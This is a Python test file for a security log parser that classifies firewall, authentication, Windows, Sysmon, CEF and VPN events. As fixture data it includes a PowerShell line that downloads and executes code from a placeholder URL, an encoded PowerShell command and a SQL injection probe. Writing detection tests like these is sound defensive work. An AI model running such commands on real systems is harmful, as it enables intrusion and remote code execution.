from datetime import datetime, timezone

from app.parsers.detector import parse_logs


def test_parse_syslog_firewall_and_waf():
    raw = "\n".join([
        "2026-12-12T10:01:00Z fw-edge01 kernel: DENY IN=eth0 SRC=185.220.101.44 DST=10.10.1.5 PROTO=TCP SPT=51234 DPT=22",
        "2026-12-12T10:01:05+02:00 waf-01 nginx: action=BLOCK src_ip=45.95.147.12 dst_ip=10.10.2.20 dst_port=443 uri=/wp-login.php status=403",
    ])
    events, warnings = parse_logs(raw)
    assert warnings == []
    assert len(events) == 2
    assert events[0].source == "syslog"
    assert events[0].timestamp.tzinfo == timezone.utc
    assert events[0].timestamp.hour == 8
    assert events[0].src_ip == "45.95.147.12"
    assert events[1].src_ip == "185.220.101.44"
    assert events[1].dst_port == 22
    assert events[1].action == "DENY"


def test_parse_auth_logs_ssh_and_sudo():
    raw = "\n".join([
        "Dec 12 10:05:11 bastion-01 sshd[4412]: Failed password for admin from 91.214.124.88 port 54012 ssh2",
        "Dec 12 10:06:02 bastion-01 sshd[4490]: Accepted password for svc_deploy from 91.214.124.88 port 54110 ssh2",
        "Dec 12 10:06:30 bastion-01 sudo[4510]: svc_deploy : TTY=pts/0 ; PWD=/home/svc_deploy ; USER=root ; COMMAND=/bin/bash",
    ])
    events, warnings = parse_logs(raw)
    assert warnings == []
    assert len(events) == 3
    assert all(e.source == "auth" for e in events)
    assert events[0].action == "AUTH_FAIL"
    assert events[0].user == "admin"
    assert events[0].src_ip == "91.214.124.88"
    assert events[1].action == "AUTH_SUCCESS"
    assert events[1].user == "svc_deploy"
    assert events[2].action == "PRIV_ESC"
    assert "sudo_root" in events[2].signal_tags


def test_parse_windows_json_and_xml_events():
    raw = "\n".join([
        '{"TimeCreated":"2026-12-12T10:10:00Z","Computer":"DC01.kness.local","EventID":4688,"SubjectUserName":"svc_deploy","NewProcessName":"powershell.exe","CommandLine":"powershell.exe -enc SQBFAFgA"}',
        '<Event><System><EventID>4698</EventID><TimeCreated SystemTime="2026-12-12T10:12:00Z"/><Computer>DC01.kness.local</Computer></System><EventData><Data Name="SubjectUserName">svc_deploy</Data><Data Name="TaskName">\\Updater\\SyncTask</Data></EventData></Event>',
    ])
    events, warnings = parse_logs(raw)
    assert warnings == []
    assert len(events) == 2
    assert events[0].source == "windows"
    assert events[0].event_code == "4688"
    assert events[0].host == "DC01.kness.local"
    assert "encoded_powershell" in events[0].signal_tags
    assert events[1].event_code == "4698"
    assert "scheduled_task" in events[1].signal_tags


def test_parse_handles_malformed_lines_and_time_window():
    raw = "\n".join([
        "",
        "not a valid log line at all",
        "2026-12-12T09:00:00Z fw-edge01 kernel: DENY IN=eth0 SRC=1.2.3.4 DST=10.0.0.1 PROTO=TCP DPT=80",
        "2026-12-12T10:30:00Z fw-edge01 kernel: DENY IN=eth0 SRC=5.6.7.8 DST=10.0.0.1 PROTO=TCP DPT=443",
    ])
    events, warnings = parse_logs(
        raw,
        start_time=datetime(2026, 12, 12, 10, 0, 0, tzinfo=timezone.utc),
        end_time=datetime(2026, 12, 12, 11, 0, 0, tzinfo=timezone.utc),
    )
    assert len(events) == 1
    assert events[0].src_ip == "5.6.7.8"
    assert len(warnings) == 1


def test_parse_windows_evtx_csv_and_sysmon_events():
    csv_payload = "\n".join([
        "TimeCreated,EventID,Computer,TargetUserName,IpAddress,LogonType,TicketEncryptionType,ServiceName,TargetImage,TargetFilename,QueryName,ScriptBlockText",
        "12/12/2026 10:15:00 AM,4624,RDP-SRV01.kness.local,o.koval,91.214.124.88,10,,,,,,",
        "2026-12-12T10:16:00Z,4769,DC01.kness.local,o.koval,10.10.2.25,,0x17,mssql_svc,,,,",
        "2026-12-12T10:17:00Z,10,DC01.kness.local,o.koval,,,,,C:\\Windows\\System32\\lsass.exe,,,",
        "2026-12-12T10:18:00Z,11,DC01.kness.local,o.koval,,,,,,C:\\Temp\\loot.7z,,",
        "2026-12-12T10:19:00Z,22,DC01.kness.local,o.koval,,,,,,,update.microsoft.com,",
        "2026-12-12T10:20:00Z,4104,DC01.kness.local,o.koval,,,,,,,,IEX (New-Object Net.WebClient).DownloadString('http://x')",
    ])
    events, warnings = parse_logs(csv_payload)
    assert warnings == []
    assert len(events) == 6
    assert "rdp_logon" in events[0].signal_tags
    assert "kerberoasting" in events[1].signal_tags
    assert "credential_dump" in events[2].signal_tags
    assert "archive_collection" in events[3].signal_tags
    assert events[4].is_noise_candidate is True
    assert events[4].noise_reason == "routine_dns_query"
    assert "encoded_powershell" in events[5].signal_tags


def test_parse_cef_and_vpn_and_group_escalation():
    raw = "\n".join([
        "CEF:0|Fortinet|FortiWeb|7.4|1001|SQL Injection|9|rt=2026-12-12T11:00:00Z dvchost=waf-01 src=45.95.147.12 dst=10.10.2.20 dpt=443 act=blocked request=/api/login?u=1+UNION+SELECT+1",
        "2026-12-12T11:01:00Z fw-edge01 CEF:0|PaloAlto|PAN-OS|11.0|2002|Large Outbound Transfer|8|src=10.10.2.25 dst=198.51.100.99 dpt=443 act=allowed suser=o.koval out=25000000",
        "2026-12-12T11:02:00Z vpn-gw01 vpn-auth[2201]: Failed authentication for user=o.koval src_ip=91.214.124.88 reason=bad_password",
        "2026-12-12T11:03:00Z bastion-01 usermod[4900]: add 'o.koval' to shadow group 'sudo'",
    ])
    events, warnings = parse_logs(raw)
    assert warnings == []
    assert len(events) == 4
    assert "web_exploit_probe" in events[0].signal_tags
    assert "data_exfil" in events[1].signal_tags
    assert events[2].action == "AUTH_FAIL"
    assert "vpn_auth_failure" in events[2].signal_tags
    assert events[3].action == "PRIV_GROUP_ADD"
    assert "priv_group_modify" in events[3].signal_tags
